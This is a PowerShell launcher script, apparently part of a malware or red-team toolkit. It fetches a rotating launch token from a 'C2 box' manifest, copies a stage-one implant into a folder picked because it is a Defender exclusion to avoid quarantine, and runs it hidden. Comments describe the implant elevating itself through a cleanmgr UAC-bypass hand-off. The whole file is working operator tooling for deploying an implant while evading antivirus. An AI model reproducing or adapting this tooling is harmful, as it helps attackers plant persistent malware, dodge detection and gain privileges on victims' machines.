# rbh-run.ps1 - launch stage 1 with TODAY's token, read from the live manifest.
#
# The daily rotation replaces the launch token, and a stale token makes stage 1
# exit silently at the launch gate. Never type the token by hand: this pulls
# manifest.txt from the C2 box and uses whatever is current.
#
#   powershell -File tools\rbh-run.ps1              # launch unelevated
#   powershell -File tools\rbh-run.ps1 -NoLaunch    # just print the token
param(
    [string]$Distro = 'Ubuntu',
    [string]$Stage1Source = '/opt/rbh-builder/out/stage1.exe',
    # Inside the repo on purpose: the bench folder is a Defender exclusion,
    # the temp dir is not - a fresh stage1.exe there gets quarantined.
    [string]$WorkDir = (Join-Path $PSScriptRoot '..\.rbh-run'),
    [switch]$NoLaunch
)

$ErrorActionPreference = 'Stop'

# Wake the C2 box and read the manifest.
$manifest = wsl -d $Distro -u root -- cat /srv/payload/manifest.txt 2>$null
if ($LASTEXITCODE -ne 0 -or -not $manifest) {
    throw "manifest unreachable - is the C2 box up? (wsl -d $Distro)"
}
$match = ($manifest | Select-String -Pattern '^launch=([0-9a-f]{14})$').Matches
if (-not $match) { throw 'no launch token in manifest.txt' }
$token = $match.Groups[1].Value
Write-Host "[+] launch token: $token"
if ($NoLaunch) { $token; return }

# Stage 1 rides out of the deployed build, copied to a Windows path.
New-Item -ItemType Directory -Force $WorkDir | Out-Null
$stage1 = Join-Path $WorkDir 'stage1.exe'
$wslWork = '/mnt/' + $WorkDir.Substring(0, 1).ToLower() + ($WorkDir.Substring(2) -replace '\\', '/')
wsl -d $Distro -u root -- cp $Stage1Source $wslWork/stage1.exe
if (-not (Test-Path $stage1)) { throw "could not copy $Stage1Source out of the C2 box" }

# Unelevated on purpose: stage 1 elevates itself through the cleanmgr hand-off.
# Output is redirected so the long-lived implant never holds our stdout pipe
# open (that is what made the caller hang).
$proc = Start-Process -FilePath $stage1 -ArgumentList "--rbh-run=$token" -WindowStyle Hidden `
    -RedirectStandardOutput (Join-Path $WorkDir 'stage1.out') `
    -RedirectStandardError (Join-Path $WorkDir 'stage1.err') -PassThru
Write-Host "[+] stage 1 launched (unelevated, pid $($proc.Id)) from $stage1"
